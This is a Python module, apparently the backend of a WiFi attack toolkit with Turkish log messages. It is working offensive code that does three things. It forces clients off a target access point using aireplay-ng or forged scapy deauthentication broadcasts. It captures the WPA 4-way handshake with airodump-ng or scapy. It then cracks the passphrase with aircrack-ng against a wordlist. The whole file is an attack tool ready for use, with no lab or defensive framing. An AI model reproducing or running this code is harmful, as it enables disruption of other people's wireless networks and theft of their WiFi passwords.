#!/usr/bin/env python3
import subprocess
import threading
import time
import os
import glob
import shutil

CAPTURES_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'captures')
os.makedirs(CAPTURES_DIR, exist_ok=True)

SCAPY_AVAILABLE = False
try:
    from scapy.all import sniff, Dot11, Dot11Beacon, EAPOL, wrpcap, rdpcap
    SCAPY_AVAILABLE = True
except ImportError:
    pass

_hs_state = {}
_bf_state = {}
_hs_threads = {}
_bf_threads = {}

def _ts():
    return time.strftime('%H:%M:%S')

def _safe_bssid(bssid: str) -> str:
    return bssid.replace(':', '-')

def _log(state_dict, bssid, msg):
    entry = f'[{_ts()}] {msg}'
    state_dict.setdefault(bssid, {}).setdefault('log', []).append(entry)
    if len(state_dict[bssid]['log']) > 300:
        state_dict[bssid]['log'].pop(0)

def _get_monitor_iface():
    try:
        for iface in sorted(os.listdir('/sys/class/net')):
            if os.path.exists(f'/sys/class/net/{iface}/wireless') or\
               os.path.exists(f'/sys/class/net/{iface}/phy80211'):
                return iface
    except Exception:
        pass
    return 'wlan0'

def _stop_wifi_engine_scan():
    """wifi_engine scan thread'ini güvenli şekilde durdur."""
    try:
        import wifi_engine
        wifi_engine._state['scanning'] = False
        wifi_engine._state['deauthing'] = False
        wifi_engine._state['beacon_spamming'] = False
                                
        wifi_engine._interface_busy.clear()
        time.sleep(0.5)
    except Exception:
        pass

def _set_monitor(iface: str, channel: int = 6) -> bool:
    try:
                              
        subprocess.run(['sudo', 'nmcli', 'device', 'disconnect', iface],
                       capture_output=True, timeout=5)
        subprocess.run(['sudo', 'nmcli', 'device', 'set', iface, 'managed', 'no'],
                       capture_output=True, timeout=5)
        time.sleep(0.3)
        subprocess.run(['sudo', 'ip', 'link', 'set', iface, 'down'],
                       capture_output=True, timeout=5)
        r = subprocess.run(['sudo', 'iw', 'dev', iface, 'set', 'type', 'monitor'],
                           capture_output=True, timeout=5)
        subprocess.run(['sudo', 'ip', 'link', 'set', iface, 'up'],
                       capture_output=True, timeout=5)
        time.sleep(0.3)
        subprocess.run(['sudo', 'iw', 'dev', iface, 'set', 'channel', str(channel)],
                       capture_output=True, timeout=5)
                 
        chk = subprocess.run(['iw', 'dev', iface, 'info'],
                              capture_output=True, text=True, timeout=3)
        if 'monitor' in chk.stdout:
            return True
                             
        if shutil.which('airmon-ng'):
            subprocess.run(['sudo', 'airmon-ng', 'check', 'kill'],
                           capture_output=True, timeout=8)
            subprocess.run(['sudo', 'airmon-ng', 'start', iface, str(channel)],
                           capture_output=True, timeout=10)
        return r.returncode == 0
    except Exception:
        return False

def _set_managed(iface: str):
    try:
        subprocess.run(['sudo', 'ip', 'link', 'set', iface, 'down'],
                       capture_output=True, timeout=5)
        subprocess.run(['sudo', 'iw', 'dev', iface, 'set', 'type', 'managed'],
                       capture_output=True, timeout=5)
        subprocess.run(['sudo', 'ip', 'link', 'set', iface, 'up'],
                       capture_output=True, timeout=5)
        subprocess.run(['sudo', 'nmcli', 'device', 'set', iface, 'managed', 'yes'],
                       capture_output=True, timeout=5)
    except Exception:
        pass

def _lock_channel(iface: str, channel: int):
    """Kanalı kilitle — airodump/aireplay çakışmasını önler."""
    try:
        subprocess.run(['sudo', 'iw', 'dev', iface, 'set', 'channel', str(channel)],
                       capture_output=True, timeout=3)
    except Exception:
        pass

def _check_handshake_in_file(cap_file: str, bssid: str) -> bool:
    """
    Handshake tespiti — 3 yöntem:
    1. Scapy ile EAPOL sayımı (en güvenilir)
    2. aircrack-ng çıktısını doğru parse et
    3. Dosya boyutu kontrolü (son çare)
    """
    if not os.path.exists(cap_file) or os.path.getsize(cap_file) < 200:
        return False

                                  
    if SCAPY_AVAILABLE:
        try:
            pkts = rdpcap(cap_file)
            eapol_count = sum(1 for p in pkts if p.haslayer(EAPOL))
                                                              
            if eapol_count >= 2:
                return True
        except Exception:
            pass

                                            
    if shutil.which('aircrack-ng'):
        try:
            r = subprocess.run(
                ['aircrack-ng', '-b', bssid, cap_file],
                capture_output=True, text=True, timeout=8
            )
            output = r.stdout + r.stderr
                                                                  
            if 'no valid wpa' in output.lower():
                return False
            if '0 handshake' in output.lower():
                return False
                                 
            if '1 handshake' in output.lower():
                return True
            if 'handshake' in output.lower() and 'no' not in output.lower():
                return True
        except Exception:
            pass

    return False

def _send_deauth_burst(iface: str, bssid: str, channel: int, log_fn):
    """
    Deauth gönder — önce kanalı kilitle, sonra aireplay-ng.
    aireplay-ng airodump-ng ile aynı anda çalışabilir (farklı işlem).
    """
    try:
        _lock_channel(iface, channel)
        log_fn(f'[*] Deauth burst → {bssid} CH{channel}...')
        proc = subprocess.Popen(
            ['sudo', 'aireplay-ng', '--deauth', '10', '-a', bssid,
             '--ignore-negative-one', iface],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True
        )
        try:
            proc.communicate(timeout=12)
            log_fn(f'[+] Deauth burst tamamlandı. 4-way handshake bekleniyor...')
        except subprocess.TimeoutExpired:
            proc.kill()
            log_fn('[~] Deauth burst zaman aşımı — yakalamaya devam...')
    except FileNotFoundError:
        log_fn('[!] aireplay-ng bulunamadı: sudo apt install aircrack-ng')
                                    
        _send_deauth_scapy(iface, bssid, channel, log_fn)
    except Exception as e:
        log_fn(f'[~] Deauth uyarısı: {e}')

def _send_deauth_scapy(iface: str, bssid: str, channel: int, log_fn):
    """aireplay-ng yoksa scapy ile deauth gönder."""
    if not SCAPY_AVAILABLE:
        log_fn('[!] Scapy da yok — deauth gönderilemedi')
        return
    try:
        from scapy.all import RadioTap, Dot11Deauth, sendp
        _lock_channel(iface, channel)
        pkt = (RadioTap() /
               Dot11(addr1='ff:ff:ff:ff:ff:ff', addr2=bssid, addr3=bssid) /
               Dot11Deauth(reason=7))
        sendp(pkt, iface=iface, count=64, inter=0.05, verbose=False)
        log_fn('[+] Scapy deauth burst gönderildi.')
    except Exception as e:
        log_fn(f'[~] Scapy deauth hatası: {e}')

def _scapy_capture_worker(bssid: str, channel: int, iface: str, state: dict,
                           cap_file: str, log_fn):
    """
    airodump-ng yoksa scapy ile EAPOL yakala.
    """
    if not SCAPY_AVAILABLE:
        log_fn('[!] Scapy yok — airodump-ng de yok. Yakalama yapılamıyor.')
        state['status'] = 'ERROR'
        return

    log_fn('[*] Scapy EAPOL capture motoru başlatılıyor...')
    captured_pkts = []
    eapol_count = [0]

    def _handler(pkt):
        if not state['active']:
            return
        captured_pkts.append(pkt)
        if pkt.haslayer(EAPOL):
            eapol_count[0] += 1
            log_fn(f'[+] EAPOL frame #{eapol_count[0]} yakalandı!')
            if eapol_count[0] >= 2:
                state['eapol_ready'] = True

    try:
        sniff(
            iface=iface,
            prn=_handler,
            store=False,
            stop_filter=lambda p: not state['active'] or eapol_count[0] >= 4,
            timeout=85
        )
        if captured_pkts:
            wrpcap(cap_file, captured_pkts)
            log_fn(f'[+] {len(captured_pkts)} paket kaydedildi → {os.path.basename(cap_file)}')
        if eapol_count[0] >= 2:
            state['cap_file'] = cap_file
            state['status'] = 'CAPTURED'
            log_fn(f'[+] ✅ WPA HANDSHAKE YAKALANDI! ({eapol_count[0]} EAPOL frame)')
        else:
            log_fn(f'[!] Yeterli EAPOL frame yok ({eapol_count[0]}/2)')
    except Exception as e:
        log_fn(f'[!] Scapy capture hatası: {e}')

def _capture_worker(bssid: str, channel: int, ssid: str, iface: str):
    state = _hs_state[bssid]
    safe = _safe_bssid(bssid)
    cap_prefix = os.path.join(CAPTURES_DIR, f'hs_{safe}')

    def log_fn(msg):
        _log(_hs_state, bssid, msg)

                          
    _stop_wifi_engine_scan()

    log_fn(f'[*] Handshake yakalama başlatıldı: {ssid} ({bssid})')
    log_fn(f'[*] Interface: {iface} | Kanal: {channel}')
    log_fn(f'[*] {iface} → monitor moda alınıyor, CH{channel} kilitleniyor...')

                             
    try:
        import wifi_engine
        wifi_engine._interface_busy[iface] = f'HANDSHAKE_{safe}'
    except Exception:
        pass

    if not _set_monitor(iface, channel):
        log_fn('[!] Monitor mod ayarlanamadı, yine de devam ediliyor...')
    else:
        log_fn(f'[+] Monitor mod aktif — CH{channel} kilitlendi.')

    state['status'] = 'CAPTURING'
    dump_proc = None
    airodump_available = bool(shutil.which('airodump-ng'))

    try:
        if airodump_available:
                                    
            dump_cmd = [
                'sudo', 'airodump-ng',
                '--bssid', bssid,
                '--channel', str(channel),
                '--write', cap_prefix,
                '--output-format', 'pcap',
                '--write-interval', '1',
                iface
            ]
            dump_proc = subprocess.Popen(
                dump_cmd,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL
            )
            state['_dump_proc'] = dump_proc
            log_fn(f'[*] airodump-ng başlatıldı (PID {dump_proc.pid})')
            time.sleep(3)                                    

            if state['active']:
                _send_deauth_burst(iface, bssid, channel, log_fn)

            cap_found = False
            timeout_sec = 120
            elapsed = 0
            last_deauth = 0

            while state['active'] and elapsed < timeout_sec:
                time.sleep(2)
                elapsed += 2
                last_deauth += 2

                if elapsed % 10 == 0:
                    log_fn(f'[~] Dinleniyor... {elapsed}s / {timeout_sec}s | CH{channel}')

                                                   
                if last_deauth >= 25:
                    last_deauth = 0
                    if state['active']:
                        _send_deauth_burst(iface, bssid, channel, log_fn)

                                         
                if dump_proc.poll() is not None:
                    log_fn('[!] airodump-ng beklenmedik şekilde kapandı.')
                    break

                                                                                   
                cap_files = (glob.glob(cap_prefix + '-*.cap') +
                             glob.glob(cap_prefix + '*.cap') +
                             glob.glob(cap_prefix + '*.pcap'))
                cap_files = [f for f in cap_files if os.path.getsize(f) > 100]

                if cap_files:
                    latest = sorted(cap_files)[-1]
                    if _check_handshake_in_file(latest, bssid):
                        state['cap_file'] = latest
                        state['status'] = 'CAPTURED'
                        cap_found = True
                        log_fn('[+] ✅ WPA HANDSHAKE YAKALANDI!')
                        log_fn(f'[+] Dosya: {os.path.basename(latest)}')
                        log_fn("[+] 'Kaydet' → export | 'Bruteforce' → şifre kır")
                        break

            if not cap_found and state['active']:
                                          
                cap_files = (glob.glob(cap_prefix + '-*.cap') +
                             glob.glob(cap_prefix + '*.cap') +
                             glob.glob(cap_prefix + '*.pcap'))
                cap_files = [f for f in cap_files if os.path.exists(f) and os.path.getsize(f) > 100]
                if cap_files:
                    latest = sorted(cap_files)[-1]
                    if _check_handshake_in_file(latest, bssid):
                        state['cap_file'] = latest
                        state['status'] = 'CAPTURED'
                        log_fn('[+] ✅ Son kontrol: WPA HANDSHAKE bulundu!')
                        log_fn(f'[+] Dosya: {os.path.basename(latest)}')
                    else:
                        log_fn(f'[!] {timeout_sec}s sonunda handshake yakalanamadı.')
                        log_fn('[~] İpucu: Hedefe bağlı aktif bir istemci olmalı.')
                        state['status'] = 'TIMEOUT'
                else:
                    log_fn(f'[!] Cap dosyası oluşmadı. airodump-ng/interface sorunu olabilir.')
                    state['status'] = 'TIMEOUT'
        else:
                                              
            log_fn('[~] airodump-ng bulunamadı → Scapy EAPOL motoru kullanılıyor')
            scapy_cap = cap_prefix + f'_scapy_{int(time.time())}.pcap'

                                           
            if state['active']:
                dt = threading.Thread(
                    target=_send_deauth_burst,
                    args=(iface, bssid, channel, log_fn),
                    daemon=True
                )
                dt.start()

            _scapy_capture_worker(bssid, channel, iface, state, scapy_cap, log_fn)

    except Exception as e:
        log_fn(f'[!] Kritik yakalama hatası: {e}')
        state['status'] = 'ERROR'

    finally:
        if dump_proc and dump_proc.poll() is None:
            dump_proc.terminate()
            try:
                dump_proc.wait(timeout=4)
            except Exception:
                dump_proc.kill()
        log_fn('[*] Managed moda geri dönülüyor...')
        _set_managed(iface)
        try:
            import wifi_engine
            wifi_engine._interface_busy.pop(iface, None)
        except Exception:
            pass
        state['active'] = False
        log_fn('[*] Yakalama oturumu tamamlandı.')

def start_handshake_capture(bssid: str, channel: int = 6,
                             ssid: str = 'Target', iface: str = None) -> dict:
    if bssid in _hs_state and _hs_state[bssid].get('active'):
        return {'status': 'already_active', 'bssid': bssid}
    iface = iface or _get_monitor_iface()
    _hs_state[bssid] = {
        'active': True, 'log': [], 'status': 'STARTING',
        'cap_file': None, 'ssid': ssid, 'iface': iface, 'eapol_ready': False
    }
    t = threading.Thread(
        target=_capture_worker,
        args=(bssid, channel, ssid, iface),
        daemon=True
    )
    _hs_threads[bssid] = t
    t.start()
    return {'status': 'started', 'bssid': bssid, 'iface': iface}

def stop_handshake_capture(bssid: str) -> dict:
    if bssid in _hs_state:
        _hs_state[bssid]['active'] = False
        proc = _hs_state[bssid].get('_dump_proc')
        if proc and proc.poll() is None:
            proc.terminate()
        _log(_hs_state, bssid, '[*] Kullanıcı tarafından durduruldu.')
    return {'status': 'stopped'}

def get_handshake_status(bssid: str) -> dict:
    if bssid not in _hs_state:
        return {'status': 'idle', 'log': [], 'cap_file': None}
    s = _hs_state[bssid]
    return {
        'status': s.get('status', 'idle'),
        'active': s.get('active', False),
        'log': s.get('log', []),
        'cap_file': s.get('cap_file'),
        'ssid': s.get('ssid', '')
    }

def save_handshake(bssid: str) -> dict:
    if bssid not in _hs_state or not _hs_state[bssid].get('cap_file'):
        return {'status': 'error', 'msg': 'No capture file found'}
    return {'status': 'ok', 'file': _hs_state[bssid]['cap_file']}

def list_captures() -> list:
    files = []
    patterns = ['*.cap', '*.pcap']
    all_files = []
    for pat in patterns:
        all_files += glob.glob(os.path.join(CAPTURES_DIR, pat))
    for f in sorted(set(all_files)):
        size = round(os.path.getsize(f) / 1024, 1)
        files.append({'name': os.path.basename(f), 'path': f, 'size_kb': size})
    return files

def _bruteforce_worker(bssid: str, cap_file: str, wordlist: str):
    state = _bf_state[bssid]

    def log_fn(msg):
        _log(_bf_state, bssid, msg)

    log_fn('[*] Brute-force başlatılıyor')
    log_fn(f'[*] Hedef: {bssid}')
    log_fn(f'[*] Capture: {os.path.basename(cap_file)}')
    log_fn(f'[*] Wordlist: {wordlist}')

    if not os.path.exists(cap_file):
        log_fn(f'[!] Capture dosyası bulunamadı: {cap_file}')
        state['status'] = 'ERROR'
        state['active'] = False
        return
    if not os.path.exists(wordlist):
        log_fn(f'[!] Wordlist bulunamadı: {wordlist}')
        state['status'] = 'ERROR'
        state['active'] = False
        return

    state['status'] = 'RUNNING'
    try:
        proc = subprocess.Popen(
            ['aircrack-ng', '-w', wordlist, '-b', bssid, cap_file],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True
        )
        state['_proc'] = proc
        log_fn(f'[*] aircrack-ng başlatıldı (PID {proc.pid})')

        for line in proc.stdout:
            if not state['active']:
                break
            clean = line.strip()
            if not clean:
                continue
            if any(k in clean.lower() for k in
                   ['key found', 'tested', 'current', 'master', 'keys/s', 'passphrase']):
                log_fn(f'    {clean}')
                if 'key found' in clean.lower():
                    state['result'] = clean
                    state['status'] = 'CRACKED'
                    log_fn('[+] ✅ ŞİFRE BULUNDU!')
                    log_fn(f'[+] {clean}')

        proc.wait()
        if state['status'] == 'RUNNING':
            log_fn('[!] aircrack-ng tamamlandı — wordlist içinde şifre bulunamadı.')
            state['status'] = 'NOT_FOUND'

    except FileNotFoundError:
        log_fn('[!] aircrack-ng bulunamadı: sudo apt install aircrack-ng')
        state['status'] = 'ERROR'
    except Exception as e:
        log_fn(f'[!] Hata: {e}')
        state['status'] = 'ERROR'
    finally:
        state['active'] = False
        log_fn('[*] Brute-force oturumu tamamlandı.')

def start_bruteforce(bssid: str, wordlist: str, cap_file: str = None) -> dict:
    if not cap_file:
        cap_file = _hs_state.get(bssid, {}).get('cap_file')
        if not cap_file:
            safe = _safe_bssid(bssid)
            files = (glob.glob(os.path.join(CAPTURES_DIR, f'hs_{safe}*.cap')) +
                     glob.glob(os.path.join(CAPTURES_DIR, f'hs_{safe}*.pcap')))
            if files:
                cap_file = sorted(files)[-1]
            else:
                return {'status': 'error',
                        'msg': 'Capture dosyası bulunamadı. Önce handshake yakala.'}
    if bssid in _bf_state and _bf_state[bssid].get('active'):
        return {'status': 'already_active'}
    _bf_state[bssid] = {'active': True, 'log': [], 'status': 'STARTING', 'result': None}
    t = threading.Thread(
        target=_bruteforce_worker,
        args=(bssid, cap_file, wordlist),
        daemon=True
    )
    _bf_threads[bssid] = t
    t.start()
    return {'status': 'started', 'bssid': bssid, 'cap_file': cap_file, 'wordlist': wordlist}

def stop_bruteforce(bssid: str) -> dict:
    if bssid in _bf_state:
        _bf_state[bssid]['active'] = False
        proc = _bf_state[bssid].get('_proc')
        if proc and proc.poll() is None:
            proc.terminate()
        _log(_bf_state, bssid, '[*] Kullanıcı tarafından durduruldu.')
    return {'status': 'stopped'}

def get_bruteforce_status(bssid: str) -> dict:
    if bssid not in _bf_state:
        return {'status': 'idle', 'log': [], 'result': None}
    s = _bf_state[bssid]
    return {
        'status': s.get('status', 'idle'),
        'active': s.get('active', False),
        'log': s.get('log', []),
        'result': s.get('result')
    }
